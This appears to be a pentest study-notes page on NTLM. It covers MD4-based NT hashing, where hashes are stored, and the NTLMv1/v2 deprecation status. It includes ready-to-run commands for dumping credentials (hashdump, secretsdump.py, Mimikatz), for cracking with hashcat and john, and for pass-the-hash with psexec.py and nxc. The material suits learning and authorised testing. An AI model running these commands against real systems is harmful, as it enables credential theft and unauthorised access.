---
title: "NTLM"
created: 2026-03-11
updated: 2026-12-24
type: concept
tags: [concept, hashing, windows, authentication]
---

# NTLM

**NT LAN Manager** — Windows challenge-response authentication protocol. The "NTLM hash" (properly the NT hash) is the format Windows uses to store account passwords, locally and in Active Directory.

---

## How NTLM Hashing Works

1. Take the password in Unicode (UTF-16LE)
2. Hash it with MD4
3. Result: 32 hex characters (128 bits)

![The password Lantern42 is encoded as UTF-16LE and hashed once with MD4, giving the NT hash bb45f4f710aed887f338de8e40b9a759.](../../Attachments/figures/nt-hash-from-password.svg)

You can build one by hand (OpenSSL 3 needs the legacy provider for MD4):

```bash
printf 'Lantern42' | iconv -t UTF-16LE | openssl dgst -md4 -provider legacy
# bb45f4f710aed887f338de8e40b9a759
```

No salt. Same password = same hash on every Windows machine. This makes NTLM hashes vulnerable to rainbow tables and fast cracking (billions/sec on GPU).

---

## Where NTLM Hashes Live

| Location | Description | How to Extract |
|----------|-------------|---------------|
| **SAM database** | Local account hashes (`C:\Windows\System32\config\SAM`) | `hashdump` in Meterpreter, `secretsdump.py`, boot from live USB |
| **NTDS.dit** | Domain controller — all AD account hashes | `secretsdump.py`, `ntdsutil`, DCSync attack |
| **LSASS memory** | Cached credentials in running memory | Mimikatz `sekurlsa::logonpasswords`, `procdump` + offline extraction |

### Meterpreter

```bash
meterpreter > hashdump
Administrator:500:aad3b435b51404eeaad3b435b51404ee:bb45f4f710aed887f338de8e40b9a759:::
```

The format is `user:RID:LM_hash:NT_hash:::`. The LM hash (`aad3b...`) is usually disabled (blank placeholder). The NT hash is the one you crack. An NT hash of `31d6cfe0d16ae931b73c59d7e0c089c0` is the hash of an empty password.

### Impacket secretsdump

```bash
secretsdump.py -just-dc-ntlm domain/admin:password@dc_ip
```

---

## NTLMv1 vs NTLMv2

| | NTLMv1 | NTLMv2 |
|---|--------|--------|
| **Challenge-response** | DES-based, weaker | HMAC-MD5, stronger |
| **Cracking difficulty** | Easier | Harder |
| **Modern Windows** | Protocol removed in Windows 11 24H2 and Server 2025; older versions can still negotiate it if configured | Default |
| **Hashcat mode** | 5500 | 5600 |

Some NTLMv1 cryptography is still there on 24H2 and Server 2025 for MS-CHAPv2 (PEAP and EAP Wi-Fi, VPN). The `BlockNtlmv1SSO` registry value controls it, and since the October 2026 update it blocks by default where Credential Guard is off.

Microsoft deprecated all NTLM versions in June 2024. NTLM still works, but gets no new development, and Kerberos through Negotiate is the replacement.

Both use the NT hash as the base secret. The "v1" and "v2" refer to the **network authentication protocol**, not the hash storage format.

---

## Cracking NTLM Hashes

```bash
# Hashcat
hashcat -m 1000 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# John (jumbo)
john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

NTLM is extremely fast to crack — no salt, MD4-based. A GPU tests billions per second.

A hash captured from the network (Responder, relay tools) is a NetNTLMv1 or NetNTLMv2 response, not an NT hash. It can be cracked (`-m 5500`, `-m 5600`) or relayed, but not passed.

---

## Pass-the-Hash

You don't always need to crack the hash. With the NT hash itself, you can authenticate directly:

```bash
# Impacket psexec
psexec.py -hashes aad3b435b51404eeaad3b435b51404ee:bb45f4f710aed887f338de8e40b9a759 admin@target

# NetExec (replaces CrackMapExec)
nxc smb target -u admin -H bb45f4f710aed887f338de8e40b9a759
```

Give the full 32 hex characters: a truncated hash is a different key and fails. This works because NTLM authentication uses the hash as the key — the server never sees the actual password.

---

## Related Notes

- [[Password Hashing]] — algorithm comparison, why NTLM is weak
- [[Hashcat]] / [[John Basics]] — cracking tools
- [[hashdump]] — extracting hashes via Meterpreter
- [[NTLM (NT LAN Manager)]] — the protocol exchange in detail
- [[Kerberos Authentication Flow]] — the default in Active Directory

## References

- [Microsoft Support: changes to NTLMv1 in Windows 11 24H2 and Windows Server 2025](https://support.microsoft.com/help/5066470)
- [Microsoft Learn: deprecated features for Windows client](https://learn.microsoft.com/en-us/windows/whats-new/deprecated-features)
- [Impacket: secretsdump.py and psexec.py](https://github.com/fortra/impacket)
